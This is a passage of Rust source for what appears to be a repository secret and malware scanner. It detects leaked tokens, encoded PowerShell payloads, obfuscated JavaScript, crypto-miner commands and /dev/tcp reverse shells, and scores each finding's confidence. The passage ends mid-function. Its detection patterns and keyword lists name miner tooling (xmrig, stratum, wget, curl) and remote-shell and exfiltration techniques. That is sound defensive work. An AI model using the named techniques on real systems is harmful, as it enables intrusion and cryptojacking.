use std::collections::{HashMap, HashSet};

use base64::{engine::general_purpose, Engine as _};
use regex::Regex;

use crate::commands::{
    command_tail, continued_command, executable_part, is_logged_text, is_shell_pipe, pipeline_rest,
    pipes_download_into_interpreter,
};
use crate::confidence::{calculate_entropy, get_base_confidence};
use crate::context::{
    classify_file_context, classify_file_kind, is_lockfile, is_private_network_host,
    is_plain_http, is_public_ioc, is_suspicious_host, is_trusted_installer_url, sanitize_ioc,
    strip_userinfo, url_host, BlockCommentTracker, FileKind,
};
use crate::error::AnalyzerError;
use crate::heuristics::{
    assigned_name, extract_assigned_value, has_suppression_marker, is_identifier_like,
    is_identifier_phrase, is_local_host, is_minified_line, is_placeholder_body, is_placeholder_key_body,
    is_placeholder_value, is_public_value, is_secret_name, is_variable_reference, is_weak_password,
    longest_sequential_run, looks_random, parse_url_credentials,
};
use crate::types::{AnalysisResult, FileContext, Finding, Ioc};
use crate::validators::{is_known_public_value, validate_structure, Validation};

const VERIFIED_CONFIDENCE: f64 = 0.97;
const VERIFIED_CONTEXT_FLOOR: f64 = 0.9;
const PRIVATE_KEY_MIN_BODY: usize = 100;
const COMPACT_KEY_MIN_BODY: usize = 56;
const COMPACT_KEY_PREFIXES: &[&str] = &["MC4CAQAwBQYDK2Vw", "MC4CAQAwBQYDK2Vu", "MEYCAQAwBQYDK2Vv", "MEcCAQAwBQYDK2Vx"];
const OBFUSCATED_IDENTIFIER_THRESHOLD: usize = 30;
const REVIEW_LEVEL_CONFIDENCE: f64 = 0.5;
const PLAUSIBLE_CONTEXT_FLOOR: f64 = 0.5;
const HOSTILE_SOURCE_CONFIDENCE: f64 = 0.9;
const EMBEDDED_PAYLOAD_CONFIDENCE: f64 = 0.85;
const INSTALL_HOOK_FILES: &[&str] = &["setup.py", "setup.cfg", "install.py", "postinstall.js", "preinstall.js", "install.js"];
const MAX_DECODE_DEPTH: usize = 3;
const MIN_ENCODED_LEN: usize = 20;
const MINIFIED_LINE_LENGTH: usize = 300;
const LONG_LINE_MATCH_SPAN: usize = 400;
const LONG_LINE_SCRIPT_SPAN: usize = 200;
const LONG_LINE_RETRIES: usize = 16;
const MAX_MATCH_CONTENT: usize = 512;
const NEARBY_URL_WINDOW: usize = 300;
const MIN_UTF16_BYTES: usize = 16;
const MAX_POWERSHELL_PAYLOAD: usize = 8192;
const UNDECODABLE_PAYLOAD_CONFIDENCE: f64 = 0.4;
const MAX_FINDINGS_PER_TYPE: usize = 200;
const REPORT_LEVEL_CONFIDENCE: f64 = 0.6;
const BEHAVIOR_CONTEXT_FLOOR: f64 = 0.35;
const BIDI_NEIGHBORHOOD: usize = 8;
const COMMAND_TAIL_EVIDENCE: usize = 120;
const CONTINUED_COMMAND_RULE: &str = "Remote Script Execution";
const TAIL_EVIDENCE_RULES: &[&str] =
    &["Suspicious Command", "LOLBin Remote Execution", "Credential Exfiltration"];
const MAX_KEY_CANDIDATES: usize = 256;
const BENIGN_DATA_URI_TYPES: &[&str] = &[
    "image/", "font/", "audio/", "video/", "application/pdf", "application/octet-stream",
    "application/font", "application/x-font", "application/vnd.ms-fontobject",
];

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum RuleKind {
    Prefixed,
    Contextual,
    Connection,
    PrivateKey,
    ServiceAccount,
    Indicator,
}

fn rule_kind(rule_id: &str) -> RuleKind {
    match rule_id {
        "Private Key" => RuleKind::PrivateKey,
        "GCP Service Account Key" => RuleKind::ServiceAccount,
        "Database Connection String" | "Password in URL" => RuleKind::Connection,
        "AWS Key" | "GitHub Token" | "GitHub Fine-Grained Token" | "GitLab PAT" | "Slack Token"
        | "Telegram Bot Token" | "Discord Bot Token" | "Stripe API Key" | "Stripe Secret Key"
        | "Google Cloud API Key" | "Firebase Server Key" | "DigitalOcean Token"
        | "SendGrid API Key" | "PyPI Token" | "Discord Webhook" | "Slack Incoming Webhook"
        | "OpenAI API Key" | "Anthropic API Key" | "Hugging Face Token" | "Shopify Token"
        | "Postman API Key" | "HashiCorp Vault Token" | "Age Secret Key" | "Doppler Token"
        | "Databricks Token" | "Linear API Key" | "Grafana Service Account Token"
        | "Atlassian API Token" | "NPM Auth Token" | "Slack App Token" | "Google OAuth Client Secret"
        | "GitLab Service Token" | "Stripe Webhook Secret" => RuleKind::Prefixed,
        "Generic API Key" | "Token in URL" | "AWS Secret Key" | "Azure Storage Key"
        | "Supabase Service Key" | "Mailgun API Key" | "Datadog API Key" | "Heroku API Key"
        | "Twilio Auth Token" | "JSON Web Token (JWT)" | "Hardcoded Password" => {
            RuleKind::Contextual
        }
        _ => RuleKind::Indicator,
    }
}

fn is_generic_rule(rule_id: &str) -> bool {
    matches!(rule_id, "Generic API Key" | "Token in URL")
}

fn rule_rank(rule_id: &str) -> u8 {
    if is_generic_rule(rule_id) {
        2
    } else if rule_id == "Password in URL" {
        1
    } else {
        0
    }
}

fn overlaps(spans: &[(usize, usize)], start: usize, end: usize) -> bool {
    spans.iter().any(|(s, e)| start < *e && *s < end)
}

fn decode_base64_bytes(candidate: &str) -> Option<Vec<u8>> {
    general_purpose::STANDARD
        .decode(candidate)
        .or_else(|_| general_purpose::STANDARD_NO_PAD.decode(candidate))
        .or_else(|_| general_purpose::URL_SAFE_NO_PAD.decode(candidate.trim_end_matches('=')))
        .ok()
}

fn decode_utf16le(bytes: &[u8]) -> Option<String> {
    let (pairs, rest) = bytes.as_chunks::<2>();
    if bytes.len() < MIN_UTF16_BYTES || !rest.is_empty() {
        return None;
    }
    let units: Vec<u16> = pairs.iter().map(|pair| u16::from_le_bytes(*pair)).collect();
    let ascii = units.iter().filter(|unit| (0x09..0x7f).contains(*unit)).count();
    if ascii * 10 < units.len() * 9 {
        return None;
    }
    String::from_utf16(&units).ok()
}

fn is_printable_text(text: &str) -> bool {
    text.chars().all(|c| !c.is_control() || matches!(c, '\n' | '\r' | '\t'))
}

fn decode_base64_text(candidate: &str) -> Option<String> {
    let bytes = decode_base64_bytes(candidate)?;
    let text = match String::from_utf8(bytes) {
        Ok(text) if is_printable_text(&text) => text,
        Ok(text) => decode_utf16le(text.as_bytes())?,
        Err(error) => decode_utf16le(error.as_bytes())?,
    };
    is_printable_text(&text).then_some(text)
}

fn powershell_payload(matched: &str) -> Option<String> {
    let start = matched
        .char_indices()
        .rev()
        .find(|(_, c)| !(c.is_ascii_alphanumeric() || matches!(c, '+' | '/' | '=')))
        .map(|(index, c)| index + c.len_utf8())
        .unwrap_or(0);
    let encoded = matched.get(start..)?;
    let usable = encoded.len().min(MAX_POWERSHELL_PAYLOAD) / 4 * 4;
    let bytes = decode_base64_bytes(encoded.get(..usable)?)?;
    decode_utf16le(&bytes).filter(|text| is_printable_text(text))
}

fn next_encoded_layer(decoded: &str) -> Option<&str> {
    let trimmed = decoded.trim();
    let encoded_like = trimmed.len() >= MIN_ENCODED_LEN
        && trimmed
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'=' | b'_' | b'-'));
    encoded_like.then_some(trimmed)
}

fn suspicious_rule_applies(rule_id: &str, kind: FileKind, extension: &str) -> bool {
    match rule_id {
        "NPM Dangerous Hook" | "Invisible Whitespace" => false,
        "Docker Socket Mount" => matches!(kind, FileKind::Script | FileKind::DeployConfig | FileKind::CiConfig),
        "Unsafe Deserialization" => matches!(extension, "py" | "pyw" | "php" | "rb"),
        "Remote Code Loading" => matches!(
            extension,
            "js" | "mjs" | "cjs" | "jsx" | "ts" | "tsx" | "py" | "pyw"
        ),
        "JNDI Injection" => kind != FileKind::Data || matches!(extension, "xml" | "properties"),
        _ => kind != FileKind::Data,
    }
}

const TOKEN_TAIL_RULES: &[&str] = &[
    "Google Cloud API Key", "Telegram Bot Token", "SendGrid API Key", "GitLab PAT", "PyPI Token",
    "Google OAuth Client Secret", "GitLab Service Token",
];

fn token_continues(line: &str, end: usize) -> bool {
    line.get(end..)
        .and_then(|rest| rest.bytes().next())
        .is_some_and(|b| b.is_ascii_alphanumeric() || matches!(b, b'_' | b'-'))
}

const AGE_KEY_PREFIX: &str = "AGE-SECRET-KEY-1";

fn token_body<'a>(rule_id: &str, matched: &'a str) -> &'a str {
    match rule_id {
        "Age Secret Key" => matched.get(AGE_KEY_PREFIX.len()..).unwrap_or(matched),
        _ => matched,
    }
}

const MINING_REVIEW_CONFIDENCE: f64 = 0.45;
const MINER_COMMAND_HINTS: &[&str] = &[
    "./xmrig", " -o ", "--url", "--donate-level", "--algo", "--coin", "releases/download", "wget ", "curl ",
    "nohup ", "stratum",
];

fn is_strong_mining_indicator(line: &str, start: usize, end: usize) -> bool {
    let matched = line.get(start..end).unwrap_or("").to_ascii_lowercase();
    if matched.starts_with("stratum+") || matched.contains("coinhive") {
        return true;
    }
    let lower = line.to_ascii_lowercase();
    if matched.contains("xmrig") {
        return MINER_COMMAND_HINTS.iter().any(|hint| lower.contains(hint));
    }
    let has_port = line
        .get(end..)
        .and_then(|rest| rest.strip_prefix(':'))
        .is_some_and(|rest| rest.bytes().take_while(|b| b.is_ascii_digit()).count() >= 2);
    has_port || lower.contains("stratum") || lower.contains(" -u ") || lower.contains("--user")
}

fn secret_description(rule_id: &str) -> String {
    match rule_id {
        "Generic API Key" => "Possible API key.".to_string(),
        "PowerShell Encoded" => format!("Comando suspeito: '{}'", rule_id),
        "Crypto Mining" | "Cloud Metadata SSRF" | "Tunnel Service URL" => {
            format!("Indicador suspeito: '{}'", rule_id)
        }
        "Twilio SID" | "Google OAuth Client ID" => format!("Possible exposed identifier '{}'", rule_id),
        _ => format!("Possible exposed secret '{}'", rule_id),
    }
}

const SHELL_FILE_NAMES: &[&str] = &[
    ".bashrc", ".zshrc", ".profile", ".bash_profile", ".zprofile", ".zshenv", ".envrc", "pkgbuild", "apkbuild",
    "configure", "gradlew", "mvnw",
];

fn shebang_extension(content: &str) -> Option<&'static str> {
    let line = content.lines().next()?.strip_prefix("#!")?;
    let interpreter = line
        .split_whitespace()
        .map(|part| part.rsplit('/').next().unwrap_or(part))
        .find(|part| *part != "env" && !part.starts_with('-'))?;
    Some(match interpreter {
        name if name.starts_with("python") || name.starts_with("pypy") => "py",
        "node" | "nodejs" | "deno" | "bun" | "ts-node" | "tsx" => "js",
        name if name.starts_with("ruby") => "rb",
        name if name.starts_with("perl") => "pl",
        name if name.starts_with("php") => "php",
        "pwsh" | "powershell" => "ps1",
        _ => "sh",
    })
}

fn effective_extension(file_name: &str, content: &str) -> String {
    let natural = file_extension(file_name);
    let lower = file_name.to_ascii_lowercase();
    if lower.trim_start_matches('.').contains('.') || natural == "dockerfile" {
        return natural;
    }
    if let Some(mapped) = shebang_extension(content) {
        return mapped.to_string();
    }
    if SHELL_FILE_NAMES.contains(&lower.as_str()) {
        return "sh".to_string();
    }
    natural
}

fn is_container_build_file(lower_name: &str) -> bool {
    ["dockerfile", "containerfile"].iter().any(|base| {
        lower_name == *base
            || lower_name.starts_with(&format!("{}.", base))
            || lower_name.ends_with(&format!(".{}", base))
    })
}

fn file_extension(file_name: &str) -> String {
    let lower = file_name.to_ascii_lowercase();
    if is_container_build_file(&lower) {
        return "dockerfile".to_string();
    }
    match lower.rsplit_once('.') {
        Some((_, ext)) => ext.to_string(),
        None => lower,
    }
}

fn is_js_like(extension: &str) -> bool {
    matches!(extension, "js" | "mjs" | "cjs" | "jsx" | "ts" | "tsx")
}

fn is_bundle_extension(extension: &str) -> bool {
    matches!(
        extension,
        "js" | "mjs" | "cjs" | "css" | "json" | "map" | "html" | "htm" | "svg" | "xml" | "ipynb"
    )
}

fn is_minified_file(file_name: &str, extension: &str, content: &str) -> bool {
    if !is_bundle_extension(extension) {
        return false;
    }
    if file_name.contains(".min.") || file_name.contains("-min.") || file_name.contains(".bundle.") {
        return true;
    }
    let mut lines = 0usize;
    let mut long_lines = 0usize;
    for line in content.lines() {
        if line.trim().is_empty() {
            continue;
        }
        lines += 1;
        if line.len() > MINIFIED_LINE_LENGTH {
            long_lines += 1;
        }
    }
    long_lines * 2 > lines
}

fn long_line_span_limit(rule_id: &str) -> Option<usize> {
    match rule_id {
        "Encoded Payload Execution" => None,
        "Remote Code Loading" => Some(LONG_LINE_SCRIPT_SPAN),
        _ => Some(LONG_LINE_MATCH_SPAN),
    }
}

fn next_boundary(text: &str, position: usize) -> usize {
    let mut index = position.min(text.len());
    while index < text.len() && !text.is_char_boundary(index) {
        index += 1;
    }
    index
}

fn bounded_matches<'a>(re: &Regex, text: &'a str, limit: Option<usize>) -> Vec<regex::Match<'a>> {
    let Some(limit) = limit else {
        return re.find_iter(text).collect();
    };
    let mut found = Vec::new();
    let mut position = 0;
    let mut retries = LONG_LINE_RETRIES;
    while position <= text.len() {
        let Some(m) = re.find_at(text, position) else {
            break;
        };
        if m.len() <= limit {
            position = if m.end() > position { m.end() } else { next_boundary(text, position + 1) };
            found.push(m);
            continue;
        }
        let restart = if retries > 0 {
            retries -= 1;
            m.start() + 1
        } else {
            (m.start() + 1).max(m.end().saturating_sub(limit))
        };
        position = next_boundary(text, restart);
    }
    found
}

fn line_index(content: &str) -> Vec<usize> {
    let mut starts = vec![0];
    for (index, byte) in content.bytes().enumerate() {
        if byte == b'\n' {
            starts.push(index + 1);
        }
    }
    starts
}

fn line_of(starts: &[usize], offset: usize) -> usize {
    match starts.binary_search(&offset) {
        Ok(index) => index + 1,
        Err(index) => index,
    }
}

fn line_text<'a>(content: &'a str, starts: &[usize], line: usize) -> &'a str {
    let start = starts.get(line.saturating_sub(1)).copied().unwrap_or(0);
    let end = starts.get(line).map(|e| e.saturating_sub(1)).unwrap_or(content.len());
    content.get(start..end.max(start)).unwrap_or("")
}

fn truncate(value: &str, max: usize) -> &str {
    match value.char_indices().nth(max) {
        Some((index, _)) => &value[..index],
        None => value,
    }
}

fn is_rtl_char(c: char) -> bool {
    matches!(u32::from(c), 0x0590..=0x08FF | 0xFB1D..=0xFDFF | 0xFE70..=0xFEFC)
}

fn has_rtl_neighbor(content: &str, offset: usize) -> bool {
    let mut start = offset.saturating_sub(BIDI_NEIGHBORHOOD);
    while start > 0 && !content.is_char_boundary(start) {
        start -= 1;
    }
    let end = next_boundary(content, offset + BIDI_NEIGHBORHOOD);
    let before = content.get(start..offset).unwrap_or("");
    let after = content.get(offset..end).unwrap_or("");
    let same_line_before = before.rsplit('\n').next().unwrap_or("");
    let same_line_after = after.split('\n').next().unwrap_or("");
    same_line_before.chars().chain(same_line_after.chars()).any(is_rtl_char)
}

fn is_benign_base64_context(prefix: &str) -> bool {
    let lower = prefix.to_ascii_lowercase();
    if lower.ends_with("sha512-") || lower.ends_with("sha384-") || lower.ends_with("sha256-") {
        return true;
    }
    let Some(rest) = lower.strip_suffix("base64,") else {
        return false;
    };
    let Some(start) = rest.rfind("data:") else {
        return false;
    };
    let mime = rest.get(start + 5..).unwrap_or("");
    BENIGN_DATA_URI_TYPES.iter().any(|kind| mime.starts_with(kind))
}

struct LineFlags {
    comment: Vec<bool>,
    suppressed: Vec<bool>,
}

impl LineFlags {
    fn build(content: &str, extension: &str) -> Self {
        let mut tracker = BlockCommentTracker::new(extension);
        let mut comment = Vec::new();
        let mut suppressed = Vec::new();
        for line in content.lines() {
            comment.push(tracker.update(line));
            suppressed.push(has_suppression_marker(line));
        }
        if let Some(opened) = tracker.open_since() {
            for flag in comment.iter_mut().skip(opened) {
                *flag = false;
            }
        }
        LineFlags { comment, suppressed }
    }

    fn lookup(flags: &[bool], line_number: usize) -> bool {
        line_number
            .checked_sub(1)
            .and_then(|index| flags.get(index))
            .copied()
            .unwrap_or(false)
    }

    fn is_comment(&self, line_number: usize) -> bool {
        Self::lookup(&self.comment, line_number)
    }

    fn is_suppressed(&self, line_number: usize) -> bool {
        Self::lookup(&self.suppressed, line_number)
    }
}

#[derive(Default)]
struct Seen {
    keys: HashSet<(String, String)>,
    per_type: HashMap<String, usize>,
}

impl Seen {
    fn admit(&mut self, finding: &Finding) -> bool {
        let count = self.per_type.entry(finding.finding_type.clone()).or_insert(0);
        if *count >= MAX_FINDINGS_PER_TYPE {
            return false;
        }
        if !self.keys.insert((finding.finding_type.clone(), finding.match_content.clone())) {
            return false;
        }
        *count += 1;
        true
    }
}

fn is_code_extension(extension: &str) -> bool {
    matches!(
        extension,
        "py" | "pyw" | "js" | "mjs" | "cjs" | "jsx" | "ts" | "tsx" | "go" | "rs" | "c" | "cc"
            | "cpp" | "h" | "hpp" | "java" | "kt" | "kts" | "cs" | "rb" | "php" | "sh" | "bash"
            | "zsh" | "ps1" | "swift" | "scala" | "lua" | "pl" | "dart"
    )
}

struct SourceFile<'a> {
    content: &'a str,
    starts: &'a [usize],
    flags: &'a LineFlags,
    file_path: &'a str,
    file_context: FileContext,
}

pub struct SecretAnalyzer {
    secret_patterns: Vec<(String, Regex)>,
    suspicious_patterns: Vec<(String, Regex)>,
    long_string_regex: Regex,
    base64_regex: Regex,
    hex_regex: Regex,
    url_encoded_regex: Regex,
    char_array_regex: Regex,
    url_regex: Regex,
    private_key_regex: Regex,
    obfuscated_identifier_regex: Regex,
    packer_regex: Regex,
    dev_tcp_regex: Regex,
    embedded_blob_regex: Regex,
    js_signals: Vec<(String, Regex)>,
}

fn compile(rule_id: &str, pattern: &str) -> Result<Regex, AnalyzerError> {
    Regex::new(pattern).map_err(|e| AnalyzerError::InvalidPattern {
        rule_id: rule_id.to_string(),
        source: e,
    })
}

impl SecretAnalyzer {
    /// Creates a new analyzer with the given detection rules.
    ///
    /// - `rules`: Secret detection patterns (e.g. AWS keys, tokens). Each is `(rule_id, regex)`.
    /// - `suspicious_rules`: Command/behavior patterns (e.g. reverse shells). These only run
    ///   in executable contexts (scripts, CI pipelines, deploy configs).
    ///
    /// Returns [`AnalyzerError::InvalidPattern`] if any regex is invalid.
    pub fn new(
        rules: impl IntoIterator<Item = (String, String)>,
        suspicious_rules: impl IntoIterator<Item = (String, String)>,
    ) -> Result<Self, AnalyzerError> {
        let mut secret_patterns = Vec::new();
        for (id, pattern) in rules {
            let re = compile(&id, &pattern)?;
            secret_patterns.push((id, re));
        }
        secret_patterns.sort_by_key(|(id, _)| rule_rank(id));
        let mut suspicious_patterns = Vec::new();
        for (id, pattern) in suspicious_rules {
            let re = compile(&id, &pattern)?;
            suspicious_patterns.push((id, re));
        }
        let js_signals = vec![
            ("eval".to_string(), compile("js_eval", r"\beval\s*\(")?),
            ("document.write".to_string(), compile("js_write", r"\bdocument\.write\s*\(")?),
            ("innerHTML".to_string(), compile("js_inner", r"\.innerHTML\s*=[^=]")?),
            ("unescape".to_string(), compile("js_unescape", r"\bunescape\s*\(")?),
        ];
        Ok(SecretAnalyzer {
            secret_patterns,
            suspicious_patterns,
            long_string_regex: compile("long_string_builtin", r#"["']([a-zA-Z0-9+/=,.\-_]{50,})["']"#)?,
            base64_regex: compile("base64_builtin", r"\b([A-Za-z0-9+/_-]{20,}={0,2})")?,
            hex_regex: compile(
                "hex_builtin",
                r#"(?i)(?:0x)?["']([0-9a-f]{16,})["']|\\x([0-9a-f]{2}(?:\\x[0-9a-f]{2}){7,})"#,
            )?,
            url_encoded_regex: compile(
                "url_encoded_builtin",
                r"(?i)(?:postgres|mysql|mongodb|redis|amqp|mssql)%3[aA]%2[fF]%2[fF][^\s\x22\x27]{10,}",
            )?,
            char_array_regex: compile("char_array_builtin", r"\[(\s*\d{2,3}\s*(?:,\s*\d{2,3}\s*){7,})\]")?,
            url_regex: compile(
                "url_builtin",
                r"(?i:https?)://(?:[A-Za-z0-9._~%!$&*+,;=-]+(?::[A-Za-z0-9._~%!$&*+,;=-]*)?@)?(?:\[[0-9A-Fa-f:.]+\]|[a-zA-Z0-9.\-_]+)(?::[0-9]{1,5})?(?:/[^\s<>\x22\x27]*)?",
            )?,
            private_key_regex: compile(
                "private_key_builtin",
                r"-----BEGIN ((?:EC|RSA|OPENSSH|DSA|PGP|ENCRYPTED|ANY) )?PRIVATE KEY( BLOCK)?-----",
            )?,
            obfuscated_identifier_regex: compile("obfuscator_builtin", r"\b_0x[0-9a-f]{4,6}\b")?,
            packer_regex: compile("packer_builtin", r"eval\s*\(\s*function\s*\(\s*p\s*,\s*a\s*,\s*c\s*,\s*k\s*,\s*e\s*,\s*[rd]\s*\)")?,
            dev_tcp_regex: compile("dev_tcp_builtin", r"/dev/(tcp|udp)/([^/\s]+)/")?,
            embedded_blob_regex: compile(
                "embedded_blob_builtin",
                r#"(?:[bB]|[rR][bB]|[bB][rR])?["'](?:[A-Za-z0-9+/=_\-]{40,}|(?:\\x[0-9a-fA-F]{2}){20,})["']"#,
            )?,
            js_signals,
        })
    }

    /// Analyzes the content of a single file for secrets, suspicious patterns, and IOCs.
    ///
    /// - `content`: The full text content of the file.
    /// - `file_path`: Relative path (e.g. `"src/config.py"`), used for file context classification.
    /// - `file_name`: Just the filename (e.g. `"config.py"`), used for extension-based logic.
    ///
    /// Returns an [`AnalysisResult`] with all findings and extracted IOCs.
    pub fn analyze_content(&self, content: &str, file_path: &str, file_name: &str) -> AnalysisResult {
        let mut result = AnalysisResult::new();
        let lower_name = file_name.to_ascii_lowercase();
        if is_lockfile(&lower_name) {
            return result;
        }

        let mut seen = Seen::default();
        let mut existing_iocs: HashSet<String> = HashSet::new();
        let extension = effective_extension(file_name, content);
        let file_context = classify_file_context(file_path);
        let file_kind = classify_file_kind(file_path, &lower_name, &extension);
        let minified = is_minified_file(&lower_name, &extension, content);
        let starts = line_index(content);
        let flags = LineFlags::build(content, &extension);

        let has_private_key = self.check_private_keys(
            content,
            &starts,
            Some(&flags),
            file_path,
            file_context,
            &mut seen,
            &mut result,
        );

        let lines: Vec<&str> = content.lines().collect();
        for (index, line) in lines.iter().copied().enumerate() {
            let line_number = index + 1;
            if line.trim().is_empty() {
                continue;
            }
            let is_comment = flags.is_comment(line_number);
            let long_line = minified || is_minified_line(line);

            self.check_secret_patterns(
                line,
                line_number,
                file_path,
                file_context,
                is_comment,
                long_line,
                has_private_key,
                flags.is_suppressed(line_number),
                &mut seen,
                &mut result,
            );

            if !is_comment {
                let reported = result.findings.len();
                self.check_suspicious_patterns(
                    line,
                    line_number,
                    file_path,
                    file_kind,
                    &extension,
                    file_context,
                    long_line,
                    &mut seen,
                    &mut result,
                );
                let continued = if long_line {
                    None
                } else {
                    continued_command(&lines, index, |next| !flags.is_comment(next + 1))
                };
                if let Some(command) = continued {
                    let pending = !result
                        .findings
                        .get(reported..)
                        .unwrap_or(&[])
                        .iter()
                        .any(|finding| finding.finding_type == CONTINUED_COMMAND_RULE);
                    if pending {
                        self.check_continued_command(
                            &command,
                            line_number,
                            file_path,
                            file_kind,
                            &extension,
                            file_context,
                            &mut seen,
                            &mut result,
                        );
                    }
                }
                if !long_line && is_js_like(&extension) {
                    self.check_js_signals(line, line_number, file_path, file_context, &mut seen, &mut result);
                }
            }
        }

        self.check_invisible_characters(content, &starts, file_path, &extension, file_context, &mut result);
        if is_js_like(&extension) {
            self.check_obfuscation(content, &starts, file_path, file_context, &mut result);
        }
        let source = SourceFile {
            content,
            starts: &starts,
            flags: &flags,
            file_path,
            file_context,
        };
        if !minified {
            self.check_high_entropy_strings(&source, &extension, &mut seen, &mut result);
        }
        self.check_base64_iocs(&source, &mut existing_iocs, &mut seen, &mut result);
        self.check_hex_secrets(&source, &mut existing_iocs, &mut seen, &mut result);
        self.check_url_encoded_secrets(&source, &mut existing_iocs, &mut seen, &mut result);
        self.check_char_array_secrets(&source, &mut existing_iocs, &mut seen, &mut result);
        self.extract_urls(content, file_path, &mut existing_iocs, &mut result);

        result
    }

    fn push_finding(
        result: &mut AnalysisResult,
        seen: &mut Seen,
        finding: Finding,
    ) {
        if seen.admit(&finding) {
            result.findings.push(finding);
        }
    }

    fn record(result: &mut AnalysisResult, seen: &mut Seen, finding: Finding, suppressed: bool) {
        if !suppressed {
            Self::push_finding(result, seen, finding);
        } else if result.suppressed.len() < MAX_FINDINGS_PER_TYPE {
            result.suppressed.push(finding);
        }
    }

    #[allow(clippy::too_many_arguments)]
    fn push_hidden_ioc(
        &self,
        source: &SourceFile<'_>,
        url: &str,
        encoding: (&str, &str, f64),
        line_number: usize,
        existing_iocs: &mut HashSet<String>,
        seen: &mut Seen,
        result: &mut AnalysisResult,
    ) {
        let (label, finding_type, base) = encoding;
        let clean = sanitize_ioc(url);
        if !is_public_ioc(url) || !existing_iocs.insert(clean.clone()) {
            return;
        }
        Self::push_finding(
            result,
            seen,
            Finding {
                description: format!("Obfuscated URL in {}: {}...", label, truncate(&clean, 50)),
                finding_type: finding_type.to_string(),
                file: source.file_path.to_string(),
                match_content: strip_userinfo(url),
                confidence: (base * source.file_context.multiplier()).clamp(0.0, 1.0),
                file_context: source.file_context,
                line: line_number,
            },
        );
        result.iocs.push(Ioc {
            ioc: clean,
            source_file: source.file_path.to_string(),
        });
    }

    fn score_secret(
        &self,
        rule_id: &str,
        matched: &str,
        file_context: FileContext,
        is_comment: bool,
        long_line: bool,
        has_private_key: bool,
    ) -> Option<f64> {
        let kind = rule_kind(rule_id);
        if rule_id == "PowerShell Encoded" {
            if is_comment {
                return None;
            }
            let multiplier = file_context.multiplier();
            return match powershell_payload(matched) {
                Some(_) => Some((HOSTILE_SOURCE_CONFIDENCE * multiplier).clamp(0.0, 1.0)),
                None if long_line => None,
                None => Some((UNDECODABLE_PAYLOAD_CONFIDENCE * multiplier).clamp(0.0, 1.0)),
            };
        }
        if long_line && kind != RuleKind::Prefixed {
            return None;
        }
        if is_comment && kind != RuleKind::Prefixed && rule_id != "Token in URL" {
            return None;
        }
        if is_known_public_value(matched) {
            return None;
        }
        let base = get_base_confidence(rule_id);
        let multiplier = file_context.multiplier();

        match kind {
            RuleKind::PrivateKey => None,
            RuleKind::ServiceAccount => {
                if has_private_key {
                    Some((base * multiplier).clamp(0.0, 1.0))
                } else {
                    None
                }
            }
            RuleKind::Prefixed => match validate_structure(rule_id, matched) {
                Validation::Invalid => None,
                Validation::Verified => Some(VERIFIED_CONFIDENCE * multiplier.max(VERIFIED_CONTEXT_FLOOR)),
                Validation::Weak => {
                    if is_placeholder_body(token_body(rule_id, matched)) {
                        None
                    } else {
                        Some((base.min(0.45) * multiplier).clamp(0.0, 1.0))
                    }
                }
                Validation::Plausible => {
                    if is_placeholder_body(token_body(rule_id, matched)) {
                        None
                    } else {
                        Some((base * multiplier.max(PLAUSIBLE_CONTEXT_FLOOR)).clamp(0.0, 1.0))
                    }
                }
            },
            RuleKind::Contextual => {
                let value = extract_assigned_value(matched);
                if is_variable_reference(value) || is_placeholder_value(value) {
                    return None;
                }
                match rule_id {
                    "JSON Web Token (JWT)" | "Supabase Service Key" => {
                        match validate_structure(rule_id, value) {
                            Validation::Invalid => None,
                            Validation::Verified => Some(VERIFIED_CONFIDENCE * multiplier.max(0.5)),
                            _ => Some((base * multiplier).clamp(0.0, 1.0)),
                        }
                    }
                    "Hardcoded Password" => {
                        if is_weak_password(value) || is_identifier_like(value) {
                            return None;
                        }
                        let bonus = if looks_random(value) { 0.2 } else { 0.0 };
                        Some(((base + bonus) * multiplier).clamp(0.0, 1.0))
                    }
                    _ => {
                        if rule_id == "Generic API Key" && !is_secret_name(assigned_name(matched)) {
                            return None;
                        }
                        if is_public_value(value)
                            || !looks_random(value)
                            || (is_generic_rule(rule_id) && is_identifier_phrase(value))
                        {
                            return None;
                        }
                        let entropy = calculate_entropy(value);
                        let is_hex = value.bytes().all(|b| b.is_ascii_hexdigit());
                        let mut confidence = base;
                        if entropy >= if is_hex { 3.5 } else { 4.0 } {
                            confidence += 0.1;
                        }
                        if value.len() >= 32 {
                            confidence += 0.05;
                        }
                        Some((confidence * multiplier).clamp(0.0, 1.0))
                    }
                }
            }
            RuleKind::Connection => {
                let credentials = parse_url_credentials(matched)?;
                if credentials.password.is_empty()
                    || is_variable_reference(credentials.password)
                    || is_variable_reference(credentials.user)
                    || is_weak_password(credentials.password)
                    || is_placeholder_value(credentials.password)
                {
                    return None;
                }
                let mut confidence = base;
                if is_local_host(credentials.host) {
                    confidence *= 0.5;
                }
                Some((confidence * multiplier).clamp(0.0, 1.0))
            }
            RuleKind::Indicator => Some((base * multiplier).clamp(0.0, 1.0)),
        }
    }

    #[allow(clippy::too_many_arguments)]
    fn check_secret_patterns(
        &self,
        line: &str,
        line_number: usize,
        file_path: &str,
        file_context: FileContext,
        is_comment: bool,
        long_line: bool,
        has_private_key: bool,
        suppressed: bool,
        seen: &mut Seen,
        result: &mut AnalysisResult,
    ) {
        for (id, matched, confidence) in
            self.match_secrets(line, file_context, is_comment, long_line, has_private_key)
        {
            let description = secret_description(id);
            Self::record(
                result,
                seen,
                Finding {
                    description,
                    finding_type: id.to_string(),
                    file: file_path.to_string(),
                    match_content: matched.to_string(),
                    confidence,
                    file_context,
                    line: line_number,
                },
                suppressed && rule_kind(id) != RuleKind::Indicator,
            );
        }
    }

    fn match_secrets<'a>(
        &'a self,
        line: &'a str,
        file_context: FileContext,
        is_comment: bool,
        long_line: bool,
        has_private_key: bool,
    ) -> Vec<(&'a str, &'a str, f64)> {
        let mut hits = Vec::new();
        let mut connection_spans: Vec<(usize, usize)> = Vec::new();
        let mut claimed: Vec<(usize, usize)> = Vec::new();
        for (id, re) in &self.secret_patterns {
            let generic = is_generic_rule(id);
            for m in re.find_iter(line) {
                if id == "Password in URL" && overlaps(&connection_spans, m.start(), m.end()) {
                    continue;
                }
                if TOKEN_TAIL_RULES.contains(&id.as_str()) && token_continues(line, m.end()) {
                    continue;
                }
                if generic && overlaps(&claimed, m.start(), m.end()) {
                    continue;
                }
                if !generic {
                    claimed.push((m.start(), m.end()));
                }
                let Some(confidence) =
                    self.score_secret(id, m.as_str(), file_context, is_comment, long_line, has_private_key)
                else {
                    continue;
                };
                if id == "Database Connection String" {
                    connection_spans.push((m.start(), m.end()));
